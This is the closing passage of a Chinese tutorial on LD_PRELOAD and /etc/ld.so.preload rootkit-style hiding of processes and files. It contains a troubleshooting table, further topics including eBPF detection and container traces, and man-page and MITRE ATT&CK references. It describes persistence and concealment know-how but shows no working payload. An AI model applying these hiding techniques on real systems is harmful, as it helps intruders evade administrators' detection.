| 写错 `/etc/ld.so.preload` | 全系统动态链接程序无法启动 | rescue shell 下 `sed -i '/libhide/d' /etc/ld.so.preload`，或 live 介质挂载修复 |
| 忘记 `ldconfig` 与绝对路径 | 库找不到但 `LD_PRELOAD` 手测成功 | `cat /etc/ld.so.preload` 确认是绝对路径，`ls -l` 确认文件存在且可读 |
| 用动态工具验证隐藏 | 结论自相矛盾（工具本身也被 hook） | 换静态 `busybox` 或 `strace`，两者不经过 libc 的 preload |

## 进阶方向

1. **rtld-audit 接口**：读 `la_version`/`la_objopen`/`la_symbind64` 的语义，理解它比 `LD_PRELOAD` 更靠前的原因，以及为什么 `AT_SECURE` 会一并禁用它。
2. **`/proc` 的实现细节**：读内核 `fs/proc/base.c` 与 `fs/proc/generic.c`，理解 `readdir` 的 `iterate_shared` 如何生成 PID 目录，这决定了过滤点只能落在用户态。
3. **eBPF 反制**：用 `kprobe` 挂在 `vfs_open` 与 `security_file_open` 上，观察 preload 注入进程的真实打开路径，绕开用户态的一切伪装。
4. **容器与 overlayfs 的持久化边界**：研究 upperdir 新增文件在 `docker diff`/`/proc/self/mountinfo` 里的痕迹，理解为什么 `ld.so.preload` 在容器里更容易被抓。

## 参考来源

- [ld.so(8) - dynamic linker/loader](https://man7.org/linux/man-pages/man8/ld.so.8.html) （访问于 2026-12-13）
- [readdir(3) - directory stream operations](https://man7.org/linux/man-pages/man3/readdir.3.html) （访问于 2026-12-13）
- [getdents(2) - get directory entries](https://man7.org/linux/man-pages/man2/getdents.2.html) （访问于 2026-12-13）
- [dlsym(3) - dynamic linking](https://man7.org/linux/man-pages/man3/dlsym.3.html) （访问于 2026-12-13）
- [proc(5) - process information pseudo-filesystem](https://man7.org/linux/man-pages/man5/proc.5.html) （访问于 2026-12-13）
- [auditctl(8) - control the audit system](https://man7.org/linux/man-pages/man8/auditctl.8.html) （访问于 2026-12-13）
- [capabilities(7) - Linux capabilities](https://man7.org/linux/man-pages/man7/capabilities.7.html) （访问于 2026-12-13）
- [MITRE ATT&CK T1574.006 Dynamic Linker Hijacking](https://attack.mitre.org/techniques/T1574/006/) （访问于 2026-12-13）
- [MITRE ATT&CK T1014 Rootkit](https://attack.mitre.org/techniques/T1014/) （访问于 2026-12-13）
